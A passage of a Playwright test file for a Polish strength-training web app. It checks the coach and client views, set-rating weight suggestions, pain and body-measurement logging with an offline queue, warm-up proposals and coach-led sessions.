  assert.equal(await p.$eval('#main > .card[data-card="2"]', c => c.style.transform + c.className.includes('fx-mv')), 'false');
  await p.waitForTimeout(450); await p.click('#fx-prev');                          // przycisk: ten sam łuk
  assert.deepEqual(await shown(), [1]); assert.ok(await p.$$eval('.fx-gh', g => g.length) >= 1);
  await p.waitForTimeout(600); assert.equal(await p.$$eval('.fx-gh', g => g.length), 0);
  assert.deepEqual(await a11y(p), []);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// przejście z aplikacji do panelu trenera: tylko na urządzeniu, na którym ktoś zalogował się do panelu (tr_dev)
for (const scheme of ['light', 'dark']) test(`Trener ${scheme}: „Panel trenera” tylko na urządzeniu trenera`, async () => {
  for (const dev of [false, true]) {
    const { ctx, p } = await page([], false, { scheme });
    if (dev) await ctx.addInitScript(() => { try { localStorage.setItem('tr_dev', '1'); } catch (e) {} });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.card');
    await p.click('#nav [data-tab="trener"]');
    assert.equal(!!(await p.$('#trener .trp')), dev);
    if (dev) {
      assert.equal(await p.getAttribute('#trener .trp', 'href'), 'trener.html');
      assert.ok((await p.$eval('#trener .trp', e => e.getBoundingClientRect().height)) >= 44);
      assert.deepEqual(await a11y(p), []);
      if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'trener-przycisk-' + scheme + '.png') }); }
    }
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
  // „Mój trening” trenera bez tr_dev (aplikacja z ikony na iPadzie ma osobną pamięć): przycisk z cfg.coach od serwera
  const { ctx, p } = await page([], false, { scheme, data: Object.assign({}, DATA, { cfg: Object.assign({}, DATA.cfg, { coach: true }) }) });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.card');
  await p.click('#nav [data-tab="trener"]');
  assert.equal(await p.getAttribute('#trener .trp', 'href'), 'trener.html');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// 30.11: urządzenie trenera z „Mój trening” (tr_own): link klienta = „Widok klienta” bez nadpisania klucza, bez linku = plan trenera
for (const scheme of ['light', 'dark']) test(`Mój trening ${scheme}: link klienta na urządzeniu trenera nie zastępuje jego planu`, async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { scheme });
  await ctx.addInitScript(() => { try { localStorage.setItem('tr_dev', '1'); localStorage.setItem('tr_own', 'k0123456789a'); if (!localStorage.getItem('key')) localStorage.setItem('key', 'k0123456789a'); } catch (e) {} });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.card');
  assert.equal(calls.find(c => c.fn === 'getData').key, 'kabc');
  assert.ok(await p.evaluate(() => document.body.classList.contains('view')));
  assert.match(await p.textContent('#eyebrow'), /Widok klienta · Robert/);
  assert.equal((await p.textContent('#live-back')).trim(), 'Mój trening');
  assert.equal(await p.evaluate(() => localStorage.getItem('key')), 'k0123456789a', 'pamięć zostaje przy planie trenera');
  assert.match(p.url(), /\?k=kabc/, 'klucz klienta zostaje w adresie: przeładowanie = dalej widok klienta');
  await p.click('#nav [data-tab="trener"]');
  assert.equal(await p.$('#trener .trp'), null, 'w widoku klienta bez przejścia do panelu');
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'widok-klienta-' + scheme + '.png') }); }
  // „✕ Mój trening” → plan trenera (adres bez klucza), „Panel trenera” wraca
  await p.click('#live-back'); await p.waitForFunction(() => !document.body.classList.contains('view') && document.querySelector('.card'));
  assert.equal(calls.filter(c => c.fn === 'getData').pop().key, 'k0123456789a');
  assert.doesNotMatch(p.url(), /k=/);
  await p.click('#nav [data-tab="trener"]');
  assert.ok(await p.$('#trener .trp'));
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// v70: zejście po 🟡 / 🔴 w bojach z „max dziś” (sufit = plan) i podpowiedź drop setu po ostatniej serii
const SNATCH = (simple) => ({ cfg: { name: 'Robert', pain: false, simple, extra: 0, olyCeil: 0.05 },
  plan: [{ week: 1, day: 'S1', title: 'H2', date: '2026-11-17', order: 1, name: 'Snatch', prio: 'A', sets: 5, reps: '2', pct: 0.75, kg: 112.5, rpe: '', note: '', extra: 0, drop: 0, block: 'H2', group: 'R', swaps: [] }],
  logs: [], sessions: [], readiness: [] });
for (const [mode, simple, scheme] of [['pro', false, 'light'], ['pro', false, 'dark'], ['prosty', true, 'light'], ['prosty', true, 'dark']])
test(`Boje (${mode}, ${scheme}): po 🟡 „max dziś” zablokowane i kolejne serie na kg z planu, po 🔴 to samo, po 🔴 na ostatniej „+ drop set” −10%`, async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: SNATCH(simple), scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set.oly');
  const S = n => `.set[data-o="1"][data-s="${n}"]`;
  assert.match(await p.textContent('.rx'), /max dziś 120 kg/);                                    // 1RM 150 × (0,75 + 0,05)
  assert.equal(await p.$('.mxd.lock'), null);
  assert.equal(await p.isVisible('.mxd small'), false);
  await rate(p, 1, 'L');
  assert.match(await p.textContent('.sug'), simple ? /Łatwo: możesz dołożyć 2,5 kg/ : /Łatwo: zostań przy 112,5 kg\. Do 120 kg dokładasz tylko po bardzo łatwym/);   // PRO: wariant b
  // S2 na 120 (sufit dnia) = Średnio → wracasz do planu
  await p.fill(S(2) + ' .kg', '120'); await p.$eval(S(2) + ' .kg', e => e.blur()); await rate(p, 2, 'S');
  assert.deepEqual((({ kg, ocena, rpe }) => ({ kg, ocena, rpe }))(lastSet(calls)), { kg: 120, ocena: 'S', rpe: 8 });   // zapis bez zmian
  assert.equal((await p.textContent('.sug')).trim(), '🟡 → wracasz do planu (112,5 kg).');
  assert.deepEqual(await Promise.all([3, 4, 5].map(n => fval(p, S(n) + ' .kg'))), ['112,5', '112,5', '112,5']);
  assert.deepEqual(await p.$$eval(S(3) + ' .kg', i => i.map(x => x.value)), ['']);                 // podpowiedź, nie wpis: klient może nadpisać
  assert.ok(await p.$('.mxd.lock'));
  assert.match(await p.textContent('.mxd'), /zablokowane/);
  assert.equal(await p.isVisible('.mxd small'), true);
  assert.equal(await p.$('.sug [data-setkg]'), null);                                           // domyślne już ustawione
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `zejscie-${mode}-${scheme}.png`) }); }
  // ręczne nadpisanie: S3 znów 120 i Walka → znów plan (🔴); S4 ✓ na pustym polu = 112,5
  await p.fill(S(3) + ' .kg', '120'); await p.$eval(S(3) + ' .kg', e => e.blur());
  assert.equal(await p.$eval('.sug [data-setkg]', b => b.dataset.setkg), '112.5');             // wpisane ręcznie zostaje, „Ustaw” wraca
  await rate(p, 3, 'W');
  assert.equal(lastSet(calls).kg, 120);
  assert.equal((await p.textContent('.sug')).trim(), '🔴 → wracasz do planu (112,5 kg).');
  await rate(p, 4, 'L');
  assert.equal(lastSet(calls).kg, 112.5);
  assert.match(await p.textContent('.sug'), /Łatwo, ale po 🟡 sufit to plan: zostań przy 112,5 kg/);
  // ostatnia seria Walka → podpowiedź drop setu −10% w dół do 2,5 kg
  await rate(p, 5, 'W');
  assert.match(await p.textContent('.sug'), /🔴 → serie z planu zrobione\. Jeśli chcesz dołożyć: \+ drop set 100 kg \(−10%\)/);
  if (process.env.SCREENS !== '0') { await p.$eval('.sug', e => e.scrollIntoView({ block: 'center' })); await p.screenshot({ path: path.join(SCREENS, `zejscie-drop-${mode}-${scheme}.png`) }); }
  await p.click('.sug [data-dropkg="100"]'); await p.waitForSelector('.set[data-o="1"][data-k="d"]');
  assert.equal(await fval(p, '.set[data-o="1"][data-s="D1"] .kg'), '100');
  assert.equal(await p.$('.sug.drop'), null);                                                    // drop set dodany: podpowiedź znika
  assert.deepEqual(await a11y(p), []);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// v70: Dyspozycja → „Ból / napięcie” w dowolny dzień (zakładka Stan), kilka miejsc naraz, usuwanie, offline przez kolejkę
for (const [mode, simple, scheme] of [['pro', false, 'light'], ['pro', false, 'dark'], ['prosty', true, 'light'], ['prosty', true, 'dark']])
test(`Stan ciała (${mode}, ${scheme}): ból / napięcie poza sesją, lista 14 dni, usuwanie, offline`, async () => {
  const calls = [], d = new Date(), z = n => String(n).padStart(2, '0'), iso = x => x.getFullYear() + '-' + z(x.getMonth() + 1) + '-' + z(x.getDate());
  const today = iso(d), old = iso(new Date(d.getTime() - 20 * 864e5)), week = iso(new Date(d.getTime() - 5 * 864e5));
  const data = Object.assign({}, simple ? DATA : PRO, { readiness: [], stan: [
    { id: 'robert|' + week + '|Biodro P', zapisano: week + 'T08:00:00.000Z', klient: 'robert', data: week, miejsce: 'Biodro', strona: 'P', ocena: 2, kontekst: 'po treningu', cwiczenie: '', notatka: '' },
    { id: 'robert|' + old + '|Bark L', zapisano: old + 'T08:00:00.000Z', klient: 'robert', data: old, miejsce: 'Bark', strona: 'L', ocena: 6, kontekst: '', cwiczenie: '', notatka: '' }] });
  const { ctx, p } = await page(calls, false, { data, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="dysp"]'); await p.waitForSelector('#dysp .stan');
  assert.equal(await p.$$eval('#dysp .stan .st-r', r => r.length), 1);                         // starsze niż 14 dni nie pokazujemy
  assert.match(await p.textContent('#dysp .stan .st-r'), /Biodro P 2\/10 · po treningu/);
  assert.equal(await p.$('#st-save'), null);
  assert.equal(await p.$('#dysp [data-st]'), null);                                             // lista miejsc zwinięta, dopóki klient jej nie otworzy
  await p.click('#st-add'); await p.click('#dysp [data-st="Kolano L"]'); await p.click('#dysp [data-st="Bark P"]');
  assert.equal(await p.isDisabled('#st-save'), true);
  const E = k => `#dysp .st-e[data-k="${k}"]`;
  await p.click(E('Kolano L') + ' .pv[data-v="3"]'); await p.click(E('Kolano L') + ' [data-ctx="w ćwiczeniu"]');
  await p.fill(E('Kolano L') + ' .st-ex', 'Przysiad tylny'); await p.fill(E('Kolano L') + ' .st-note', 'kłuje przy zejściu');
  assert.equal((await p.textContent('#st-save')).trim(), 'Zapisz 1 miejsce');
  await p.click(E('Bark P') + ' .pv[data-v="0"]'); await p.click(E('Bark P') + ' [data-ctx="spoczynek"]');
  assert.equal((await p.textContent('#st-save')).trim(), 'Zapisz 2 miejsca');
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.$eval('#dysp .stan', e => e.scrollIntoView()); await p.screenshot({ path: path.join(SCREENS, `stan-${mode}-${scheme}.png`) }); }
  await p.click('#st-save'); await p.waitForTimeout(150);
  assert.deepEqual(calls.filter(c => c.fn === 'saveStan').map(c => c.args[0]), [[
    { date: today, place: 'Kolano', side: 'L', score: 3, context: 'w ćwiczeniu', exercise: 'Przysiad tylny', note: 'kłuje przy zejściu' },
    { date: today, place: 'Bark', side: 'P', score: 0, context: 'spoczynek', exercise: '', note: '' }]]);
  assert.equal(await p.$('#dysp .st-e'), null);                                                 // formularz wyczyszczony
  assert.equal(await p.$$eval('#dysp .stan .st-r', r => r.length), 3);
  assert.match(await p.textContent('#dysp .stan .st-list'), /Kolano L 3\/10 · w ćwiczeniu: Przysiad tylny · kłuje przy zejściu/);
  assert.equal(await p.$('#dysp [data-st]'), null);                                             // po zapisie lista znów zwinięta
  // „Jak dziś?”: Biodro P sprzed 5 dni; „Zmień” podstawia poprzednie wartości, „Tak samo” zapisuje od razu, kosz cofa
  const A = '#dysp [data-ask="Biodro P"] ';
  assert.equal(await p.$$eval('#dysp [data-ask]', a => a.length), 1);
  assert.match(await p.textContent(A), /Biodro P 2\/10.*5 dni temu/);
  await p.click(A + '[data-sa="chg"]');
  assert.deepEqual(await p.$$eval(E('Biodro P') + ' .on', a => a.map(x => x.textContent)), ['2', 'po treningu']);
  if (process.env.SCREENS !== '0') { await p.$eval('#dysp .stan', e => e.scrollIntoView()); await p.screenshot({ path: path.join(SCREENS, `stan-jak-dzis-${mode}-${scheme}.png`) }); }
  assert.deepEqual(await a11y(p), []);
  await p.click(A + '[data-sa="chg"]'); assert.equal(await p.$('#dysp .st-e'), null);
  await p.click(A + '[data-sa="="]');
  assert.deepEqual((await callsOf(calls, 'saveStan', 2))[1], [{ date: today, place: 'Biodro', side: 'P', score: 2, context: 'po treningu', exercise: '', note: '' }]);
  assert.equal(await p.$('#dysp [data-ask]'), null);
  const undo = '#dysp [data-del="' + today + '|Biodro P"]'; await p.click(undo); await p.click(undo);
  await p.waitForSelector(A); await p.click(A + '[data-sa="0"]');
  assert.deepEqual((await callsOf(calls, 'saveStan', 3))[2], [{ date: today, place: 'Biodro', side: 'P', score: 0, context: '', exercise: '', note: '' }]);
  await p.click(undo); await p.click(undo); await p.waitForSelector(A);
  // nazwa dla klienta „Dół pleców (czworoboczny)”, do arkusza dalej „Czworoboczny lędźwi”
  await p.click('#st-add'); await p.click('#dysp [data-st="Czworoboczny lędźwi L"]'); await p.click(E('Czworoboczny lędźwi L') + ' .pv[data-v="3"]');
  assert.doesNotMatch(await p.textContent('#dysp .stan'), /lędźwi/);
  assert.deepEqual(await a11y(p), []);
  await p.click('#st-save');
  assert.deepEqual((await callsOf(calls, 'saveStan', 4))[3], [{ date: today, place: 'Czworoboczny lędźwi', side: 'L', score: 3, context: '', exercise: '', note: '' }]);
  assert.match(await p.textContent('#dysp .stan .st-list'), /Dół pleców \(czworoboczny\) L 3\/10/);
  const undoC = '#dysp [data-del="' + today + '|Czworoboczny lędźwi L"]'; await p.click(undoC); await p.click(undoC);
  // „Inne” z własną nazwą: bez nazwy nie da się zapisać
  await p.click('#st-add'); await p.click('#dysp [data-st="inne"]'); await p.click(E('inne') + ' .pv[data-v="4"]');
  assert.equal(await p.isDisabled('#st-save'), true);
  await p.fill(E('inne') + ' .st-place', 'stopa'); await p.click(E('inne') + ' [data-side="L"]');
  assert.equal(await p.isDisabled('#st-save'), false);
  // bez sieci: zapis i usunięcie trafiają do kolejki, po ponownym otwarciu lista je pokazuje
  await ctx.unroute('**/macros/**'); await ctx.route('**/macros/**', r => r.abort());
  await p.click('#st-save'); await p.waitForTimeout(200);
  const del = '#dysp [data-del="' + week + '|Biodro P"]';
  await p.click('#dysp .st-old summary');
  await p.click(del); assert.match(await p.textContent(del), /usuń\?/); await p.click(del); await p.waitForTimeout(200);
  assert.deepEqual((await p.evaluate(() => JSON.parse(localStorage.getItem('q_kabc')))).map(x => x.fn + ':' + JSON.stringify(x.payload)),
    ['saveStan:' + JSON.stringify([{ date: today, place: 'stopa', side: 'L', score: 4, context: '', exercise: '', note: '' }]),
     'deleteStan:' + JSON.stringify({ date: week, place: 'Biodro', side: 'P' })]);
  await p.goto(base); await p.waitForSelector('.set', { state: 'attached' });
  await p.click('#nav [data-tab="dysp"]'); await p.waitForSelector('#dysp .stan');
  const txt = await p.textContent('#dysp .stan .st-list');
  assert.match(txt, /stopa L 4\/10/);
  assert.doesNotMatch(txt, /Biodro/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// punkt 15 przeglądu v80: Postęp → Ciało (masa i obwody), tylko z cfg.body; zapis, nadpisanie dnia, usuwanie, offline
for (const [mode, simple, scheme] of [['pro', false, 'light'], ['prosty', true, 'dark']])
test(`Postęp → Ciało (${mode}, ${scheme}): pomiar masy i obwodów, wykres, zmiany, usuwanie, offline; bez flagi zakładki nie ma`, async () => {
  const calls = [], d = new Date(), z = n => String(n).padStart(2, '0'), iso = x => x.getFullYear() + '-' + z(x.getMonth() + 1) + '-' + z(x.getDate());
  const today = iso(d), w1 = iso(new Date(d.getTime() - 7 * 864e5)), w4 = iso(new Date(d.getTime() - 28 * 864e5));
  const base0 = simple ? DATA : PRO;
  { const { ctx, p } = await page([], false, { data: base0, scheme });                       // bez flagi: bez zakładki
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set'); await p.click('#nav [data-tab="postep"]'); await p.waitForSelector('[data-pt="tyd"]');
    assert.equal(await p.$('[data-pt="cialo"]'), null); await ctx.close(); }
  const data = Object.assign({}, base0, { cfg: Object.assign({}, base0.cfg, { body: true }), cialo: [
    { id: 'robert|' + w4, zapisano: w4 + 'T07:00:00.000Z', klient: 'robert', data: w4, masa: 82.4, talia: 90, biodra: '', klatka: 104, ramie: '', udo: '' },
    { id: 'robert|' + w1, zapisano: w1 + 'T07:00:00.000Z', klient: 'robert', data: w1, masa: 81.2, talia: 88.5, biodra: '', klatka: '', ramie: 36, udo: '' }] });
  const { ctx, p } = await page(calls, false, { data, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="postep"]'); await p.click('[data-pt="cialo"]'); await p.waitForSelector('#cb-save');
  assert.equal(await p.inputValue('#cb-date'), today);
  assert.equal(await p.getAttribute('[data-cb="masa"]', 'placeholder'), '81,2');            // poprzedni pomiar jako podpowiedź
  assert.match(await p.textContent('#postep'), /Ostatnio\s*81,2\s*kg · .* · −1,2 kg od/);
  assert.match(await p.textContent('.cia-p'), /Talia 88,5 cm −1,5/);
  assert.match(await p.textContent('.cia-p'), /Klatka 104 cm/);
  assert.equal(await p.$$eval('#postep .chart', c => c.length), 1);
  // zły wpis: komunikat, nic nie wysłane
  await p.fill('[data-cb="masa"]', '8'); await p.click('#cb-save');
  assert.match(await p.textContent('#postep [role=alert]'), /Masa ciała: 25–300 kg/);
  assert.equal(calls.filter(c => c.fn === 'saveCialo').length, 0);
  await p.fill('[data-cb="masa"]', '80,6'); await p.fill('[data-cb="talia"]', '87');
  assert.deepEqual(await a11y(p), []);
  assert.ok(await p.evaluate(() => document.documentElement.scrollWidth <= 390));
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `cialo-${mode}-${scheme}.png`), fullPage: true }); }
  await p.click('#cb-save'); await p.waitForTimeout(150);
  assert.deepEqual(calls.filter(c => c.fn === 'saveCialo').map(c => c.args[0]), [{ date: today, masa: 80.6, talia: 87, biodra: '', klatka: '', ramie: '', udo: '' }]);
  assert.match(await p.textContent('#postep'), /Ostatnio\s*80,6\s*kg/);
  assert.equal(await p.$$eval('#postep .st-r', r => r.length), 3);
  assert.equal((await p.textContent('#cb-save')).trim(), 'Zapisz zmiany');                  // dziś ma już pomiar: zapis go zastąpi
  assert.equal(await p.inputValue('[data-cb="masa"]'), '80,6');
  // bez sieci: poprawka dnia i usunięcie trafiają do kolejki, po ponownym otwarciu widać je w danych
  await ctx.unroute('**/macros/**'); await ctx.route('**/macros/**', r => r.abort());
  await p.fill('[data-cb="udo"]', '58'); await p.click('#cb-save'); await p.waitForTimeout(200);
  const del = `[data-cbdel="${w4}"]`;
  await p.click(del); assert.match(await p.textContent(del), /usuń\?/); await p.click(del); await p.waitForTimeout(200);
  assert.deepEqual((await p.evaluate(() => JSON.parse(localStorage.getItem('q_kabc')))).map(x => x.fn + ':' + JSON.stringify(x.payload)),
    ['saveCialo:' + JSON.stringify({ date: today, masa: 80.6, talia: 87, biodra: '', klatka: '', ramie: '', udo: 58 }), 'deleteCialo:' + JSON.stringify(w4)]);
  await p.goto(base); await p.waitForSelector('.set', { state: 'attached' });
  await p.click('#nav [data-tab="postep"]'); await p.click('[data-pt="cialo"]'); await p.waitForSelector('#cb-save');
  const txt = await p.textContent('#postep');
  assert.match(txt, /udo 58 cm/); assert.equal(await p.$(del), null);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// --- rozgrzewka przy ćwiczeniu A: propozycja z ciężaru roboczego, „Wstaw (n)”, „+ rozgrzewka” bierze kolejny krok ---
const WARM = Object.assign({}, PRO, {
  plan: [
    { week: 2, day: 'T1', title: 'Siła A', date: '2026-10-13', order: 1, name: 'Przysiad ze sztangą', prio: 'A', sets: 3, reps: '5', pct: 0.75, kg: 100, rpe: 8, note: '', extra: 0, drop: 0, block: '', group: '', swaps: [] },
    { week: 2, day: 'T1', title: 'Siła A', date: '2026-10-13', order: 2, name: 'Wiosłowanie hantlem', prio: 'B', sets: 3, reps: '10', pct: null, kg: 30, rpe: 8, note: '', extra: 0, drop: 0, block: '', group: '', swaps: [] }
  ],
  logs: []
});
for (const [mode, scheme] of [['PRO', 'light'], ['PROSTY', 'dark']]) test(`Rozgrzewka ${mode} ${scheme}: propozycja przy A, „Wstaw (4)”, ✓ zapisuje R1 z propozycją`, async () => {
  const calls = [], data = mode === 'PRO' ? WARM : Object.assign({}, WARM, { cfg: Object.assign({}, WARM.cfg, { simple: true }) });
  const { ctx, p } = await page(calls, false, { data, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  const wu = '[data-wu="1"]';
  assert.match(await p.textContent(wu), mode === 'PRO' ? /gryf × 8 · 40 × 5 · 60 × 3 · 80 × 2/ : /sam gryf × 8 · 40 × 5 · 60 × 3 · 80 × 2/);
  assert.match(await p.textContent(wu + ' button'), /Wstaw \(4\)/);
  assert.equal(await p.$('[data-wu="2"]'), null);                          // B: bez propozycji
  const shot = async n => { if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.$eval('[data-card="1"]', e => e.scrollIntoView()); await p.screenshot({ path: path.join(SCREENS, `rozgrzewka-${n}-${mode}-${scheme}.png`) }); } };
  await shot('1');
  await p.click(wu + ' button');
  assert.equal(await p.isHidden(wu), true);
  assert.deepEqual(await p.$$eval('.set[data-o="1"][data-k="w"] .kg', a => a.map(i => i.dataset.ph)), ['20', '40', '60', '80']);
  assert.deepEqual(await p.$$eval('.set[data-o="1"][data-k="w"] .reps', a => a.map(i => i.dataset.ph)), ['8', '5', '3', '2']);
  await p.click('.set[data-o="1"][data-s="R1"] .ok'); await p.waitForTimeout(100);
  assert.deepEqual((({ set, kg, reps, done }) => ({ set, kg, reps, done }))(lastSet(calls)), { set: 'R1', kg: 20, reps: 8, done: true });
  assert.equal(await p.isVisible('#rest'), false);                         // po rozgrzewce bez przerwy
  assert.deepEqual(await p.$$eval('.set[data-o="1"][data-k="p"] .kg', a => a.map(i => i.value || i.dataset.ph)), ['100', '100', '100']);   // robocze bez zmian
  await shot('2');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});
test('Prowadź: ćwiczenie z masą ciała i na czas (+ Ćwiczenie, zmień plan), − / + seria robocza', async () => {
  const day = n => dayRel(n);
  const ex = (order, name, prio, kg, reps) => ({ week: 13, day: 'T1', title: 'Nogi', date: day(0), order, name, prio, sets: 3, reps, pct: null, kg, rpe: '', note: '', extra: 1, drop: 0, block: 'B2' });
  const LD = { cfg: { name: 'Ania', pain: true, simple: false, extra: 1, swap: 'DOWOLNA', scale: 'RPE', edit: true, own: true, live: true },
    plan: [ex(1, 'Przysiad tylny', 'A', 85, '5'), ex(2, 'Plank', 'B', 'BW', '30 s')],
    logs: [1, 2, 3].map(s => ({ id: 'ania|13|T1|1|' + s, tydzien: 13, jednostka: 'T1', data: day(0), nr_cw: 1, cwiczenie: 'Przysiad tylny', seria: s, kg: 85, powt: 5, rpe: 8, wykonane: 'TAK', typ: '', zapisano: day(0) + 'T07:00:00.000Z' })),
    sessions: [] };
  const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
  const JWT = b64({ alg: 'none' }) + '.' + b64({ exp: Math.floor(Date.now() / 1000) + 3600, email: 't@example.com' }) + '.sig';
  const api = b => b.fn === 'getExNames' ? [['Squat Hold', '', 'uda']] : b.fn === 'trPlan' ? { n: 1, weeks: [13], rows: [{ week: 13, day: 'T1', order: 2, f: { sets: 4 } }] } : null;
  for (const scheme of ['light', 'dark']) {
    const calls = []; const { ctx, p } = await page(calls, false, { data: LD, api, scheme });
    await ctx.addInitScript(j => { try { localStorage.setItem('tr_tok', j); } catch (e) {} }, JWT);
    await p.goto(base + '?prowadz=ania&j=13%7CT1'); await p.waitForSelector('.set[data-o="2"]');
    // serie robocze: przysiad ma zapisane 3 z 3 → „− seria” zablokowane; plank (tryb skupienia zaczyna od niego) „+ seria” zmienia plan
    // wyraźne wyjście: „✕ Wyjdź” w pasku i w „⋯” jednostki, oba do karty klienta w panelu
    assert.equal((await p.textContent('#live-back')).trim(), 'Wyjdź');
    assert.match(await p.getAttribute('#live-back', 'href'), /trener\.html#k\/ania$/);
    assert.equal(await p.isHidden('#help-b'), true);                            // pomoc dla klienta, nie dla trenera w „Prowadź”
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `prowadz-wyjdz-${scheme}.png`), clip: { x: 0, y: 0, width: 390, height: 200 } }); }
    await p.click('#umore'); assert.match(await p.getAttribute('#u-exit', 'href'), /trener\.html#k\/ania$/); await p.click('[data-close]');
    assert.equal(await p.isDisabled('[data-tsets="1"][data-d="-1"]'), true);
    assert.equal(await p.isDisabled('[data-tsets="2"][data-d="-1"]'), false);
    await p.click('[data-tsets="2"][data-d="1"]');
    await p.waitForSelector('.set[data-o="2"][data-s="4"][data-k="p"]');
    assert.deepEqual(calls.find(c => c.fn === 'trPlan').args[1].ex, [{ order: 2, sets: '4' }]);
    // zmień plan: Plank ma już BW i czas
    await p.click('[data-tplan="2"]');
    assert.equal(await p.getAttribute('[data-kbw="bw"]', 'aria-pressed'), 'true');
    assert.equal(await p.getAttribute('[data-ktm="s"]', 'aria-pressed'), 'true');
    assert.equal(await p.inputValue('#tp-reps'), '30'); assert.equal(await p.isDisabled('#tp-kg'), true);
    assert.equal(await p.textContent('#tp-rl'), 'Sekundy');
    await p.click('[data-ktm="m"]'); assert.equal(await p.textContent('#tp-rl'), 'Metry');   // dystans (3.12)
    assert.equal(await p.getAttribute('[data-ktm="s"]', 'aria-pressed'), 'false');
    await p.click('[data-ktm="s"]');
    // priorytet i połączenie z poprzednim (obwód: oba ćwiczenia dostają tę samą literę)
    assert.equal(await p.getAttribute('[data-kpr="B"]', 'aria-pressed'), 'true');
    await p.click('[data-kpr="K"]'); await p.click('[data-klink]'); await p.click('#tp-ok');
    await p.waitForFunction(() => !document.querySelector('#tp-ok'));
    assert.deepEqual(calls.filter(c => c.fn === 'trPlan')[1].args[1].ex, [{ order: 2, prio: 'K', circuit: 'A' }, { order: 1, circuit: 'A' }]);
    // + Ćwiczenie: Squat Hold, masa ciała, na czas 3 × 20 s
    await p.click('#fx-add'); await p.fill('#ed-q', 'squat h'); await p.waitForSelector('#ed-res [data-n]'); await p.click('#ed-res [data-n]');
    await p.click('[data-kbw="bw"]'); await p.click('[data-ktm="s"]'); await p.fill('#ed-reps', '20');
    assert.equal(await p.getAttribute('[data-kpr="A"]', 'aria-pressed'), 'true');
    await p.click('[data-klink]');
    assert.equal(await p.textContent('#ed-rl'), 'Sekundy');
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `prowadz-bw-czas-${scheme}.png`) }); }
    await p.click('#ed-ok');
    await p.waitForSelector('.set[data-o="3"]');
    const ed = calls.find(c => c.fn === 'editPlan').args[0];
    assert.equal(ed.kg, 'BW'); assert.equal(ed.reps, '20 s'); assert.equal(ed.trainer, true); assert.equal(ed.prio, 'A'); assert.equal(ed.link, true);
    assert.ok(await p.$('.grp .card[data-card="3"], .grp [data-card="3"]'), 'nowe ćwiczenie w ramce serii łączonych');
    assert.equal(await p.getAttribute('.set[data-o="3"][data-s="1"] .kg', 'placeholder'), 'BW');
    assert.equal(await p.getAttribute('.set[data-o="3"][data-s="1"] .reps', 'data-u'), 'sek.');
    if (process.env.SCREENS !== '0') { await p.locator('.card[data-card]').last().scrollIntoViewIfNeeded(); await p.screenshot({ path: path.join(SCREENS, `prowadz-bw-karta-${scheme}.png`) }); }
    assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});
test('Rozgrzewka: „+ rozgrzewka” podsuwa kolejny krok propozycji, potem pusty wiersz; po zapisanej serii roboczej bez propozycji', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { data: WARM });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  for (let i = 0; i < 5; i++) await p.click('[data-warm="1"]');
  assert.deepEqual(await p.$$eval('.set[data-o="1"][data-k="w"] .kg', a => a.map(i => i.dataset.ph)), ['20', '40', '60', '80', '']);
  assert.equal(await p.isHidden('[data-wu="1"]'), true);
  await ctx.close();
  const done = Object.assign({}, WARM, { logs: [{ id: 'robert|2|T1|1|1', zapisano: '2026-10-13T10:00:00.000Z', cwiczenie: 'Przysiad ze sztangą', tydzien: 2, jednostka: 'T1', seria: 1, kg: 100, powt: 5, rpe: 8, wykonane: 'TAK', typ: '' }] });
  const b = await page([], false, { data: done });
  await b.p.goto(base + '?k=kabc'); await b.p.waitForSelector('.set[data-o="1"]');
  assert.equal(await b.p.isHidden('[data-wu="1"]'), true);
  assert.deepEqual(b.p.errors, []);
  await b.ctx.close();
});

test('Prowadź trening (tryb trenera): bilet trenera zamiast klucza, notatka, zmiana planu, + Ćwiczenie; bez biletu logowanie', async () => {
  const day = n => dayRel(n);
  const ex = (week, date, order, name, prio, kg) => ({ week, day: 'T1', title: 'Nogi', date, order, name, prio, sets: 3, reps: '5', pct: null, kg, rpe: 8, note: '', extra: 1, drop: 0, block: 'B2' });
  const LD = { cfg: { name: 'Ania', pain: true, simple: false, extra: 1, swap: 'DOWOLNA', scale: 'RPE', edit: true, own: true, live: true },
    plan: [ex(12, day(-7), 1, 'Przysiad tylny', 'A', 82.5), ex(12, day(-7), 2, 'Martwy ciąg rumuński', 'B', 70), ex(13, day(0), 1, 'Przysiad tylny', 'A', 85), ex(13, day(0), 2, 'Martwy ciąg rumuński', 'B', 70)],
